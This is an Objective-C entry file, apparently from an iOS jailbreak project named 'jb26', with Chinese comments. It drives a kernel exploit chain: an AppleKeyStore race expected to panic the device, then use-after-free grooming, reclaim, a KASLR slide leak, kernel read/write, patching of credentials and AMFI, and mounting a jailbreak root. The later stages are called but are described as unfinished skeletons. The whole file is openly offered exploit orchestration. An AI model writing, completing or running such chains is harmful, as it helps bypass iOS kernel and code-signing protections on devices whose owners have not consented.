// jb26 :: 链的执行入口
//
// 侧载进设备后，点开就是一次完整的链尝试：
//   stage1 竞态（会 panic，正常）→ stage2~4（当前是骨架）→ stage5（当前是骨架）
//
// 真机上的正确用法是先只跑 stage1，确认 panic 日志和公开 PoC 一致，
// 再去补 stage2。别一上来就串全链。
//
// 为什么要 UIApplicationMain：iOS 的 launch watchdog 只认"UiKit 启动完成"这个信号，
// 只在 main() 里死循环的 App 会在 ~20 秒被杀，竞态还没跑完就没了。
// 所以：竞态放后台线程，主线程正常走 UIKit。
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>

#include "exploit.h"
#include <pthread.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

jb26_state_t g_jb26_state = JB26_IDLE;

static FILE *g_logf = NULL;
static jb26_offsets_t g_off;

void jb26_log(const char *fmt, ...)
{
    va_list ap;
    char buf[1024];
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);

    NSString *line = [NSString stringWithFormat:@"[jb26] %s", buf];
    NSLog(@"%@", line);

    if (!g_logf) {
        NSString *path = @"/var/mobile/Documents/jb26.log";
        [[NSFileManager defaultManager] createFileAtPath:path contents:nil attributes:nil];
        g_logf = fopen(path.UTF8String, "a");
    }
    if (g_logf) {
        fprintf(g_logf, "%s\n", buf);
        fflush(g_logf);
    }
}

static jb26_offsets_t load_offsets(void)
{
    jb26_offsets_t off;
    memset(&off, 0, sizeof(off));

    NSString *path = [[NSBundle mainBundle] pathForResource:@"offsets" ofType:@"json"];
    if (!path) {
        jb26_log("没找到 offsets.json（先跑 tools/fetch_kernelcache.py + extract_offsets.py）");
        return off;
    }
    NSData *data = [NSData dataWithContentsOfFile:path];
    NSDictionary *d = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
    if (![d isKindOfClass:[NSDictionary class]]) {
        jb26_log("offsets.json 解析失败");
        return off;
    }
    #define GET(k, f) off.f = [d[k] unsignedLongLongValue]
    GET(@"kernel_base", kernel_base);
    GET(@"kernel_slide", kernel_slide);
    GET(@"kernproc", kernproc);
    GET(@"allproc", allproc);
    GET(@"amfi_ops", amfi_ops);
    GET(@"trustcache_ops", trustcache_ops);
    GET(@"pmap_ops", pmap_ops);
    GET(@"off_task_bsd_info", off_task_bsd_info);
    GET(@"off_proc_p_uid", off_proc_p_uid);
    GET(@"off_proc_p_csflags", off_proc_p_csflags);
    GET(@"off_ucred_cr_uid", off_ucred_cr_uid);
    #undef GET
    return off;
}

static BOOL g_stage1_only = YES;

static void run_stage1(void)
{
    jb26_log("stage1: AppleKeyStore 竞态（命中即 panic，属预期）");
    aks_race_run();
    jb26_log("stage1 结束：没命中。看设备负载/系统版本，或提高 AKS_ITERATIONS 再试。");
}

static void *stage_thread(void *arg)
{
    (void)arg;
    @autoreleasepool {
        run_stage1();
        if (g_stage1_only) {
            jb26_log("只跑 stage1（默认）。要串全链，用 --full 起动参数或改 g_stage1_only");
            return NULL;
        }
        if (uaf_groom() != 0) {
            jb26_log("stage2 未完成：按 TODO(1) 先定 zone class");
            return NULL;
        }
        if (uaf_reclaim() != 0) {
            jb26_log("stage3 未完成：按 TODO(2) 做占位对接");
            return NULL;
        }
        uint64_t slide = 0;
        if (uaf_leak_slide(&slide) != 0) {
            jb26_log("stage4 未完成：按 TODO(3) 先拿 slide");
            return NULL;
        }
        uaf_build_rw();
        g_jb26_state = JB26_RW_READY;
        jb26_log("r/w 就绪，slide=0x%llx", (unsigned long long)slide);
        if (jb_patch_self() == 0 && jb_patch_amfi() == 0) {
            g_jb26_state = JB26_PATCHED;
            jb_mount_jbroot();
            jb26_log("链跑完。接着跑 jb/jbinit.sh 铺 bootstrap。");
        }
    }
    return NULL;
}

@interface JBAppDelegate : UIResponder <UIApplicationDelegate>
@property (strong, nonatomic) UIWindow *window;
@end

@implementation JBAppDelegate

- (BOOL)application:(UIApplication *)application
    didFinishLaunchingWithOptions:(NSDictionary *)launchOptions
{
    self.window = [[UIWindow alloc] initWithFrame:[[UIScreen mainScreen] bounds]];
    self.window.backgroundColor = [UIColor blackColor];
    self.window.rootViewController = [[UIViewController alloc] init];
    [self.window makeKeyAndVisible];

    jb26_log("=== jb26 start: iOS %s / %s ===", JB26_TARGET_IOS, JB26_TARGET_SOC);
    g_off = load_offsets();
    jb26_set_offsets(&g_off);
    jb26_log("kernel_base=0x%llx（0 表示 offsets.json 还没填）",
             (unsigned long long)g_off.kernel_base);

    // 竞态放后台线程：主线程要留给 UIKit，否则会被 launch watchdog 杀掉
    pthread_t tid;
    if (pthread_create(&tid, NULL, stage_thread, NULL) != 0) {
        jb26_log("后台线程起不来，改在主线程跑");
        run_stage1();
    }
    return YES;
}

@end

int main(int argc, char *argv[])
{
    @autoreleasepool {
        for (int i = 1; i < argc; i++) {
            if (strcmp(argv[i], "--full") == 0) {
                g_stage1_only = NO;
            }
        }
        // 屏幕上的提示（stage1 期间设备会卡一下，这是正常的）
        printf("jb26: stage1 running, expect a panic\n");
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([JBAppDelegate class]));
    }
}
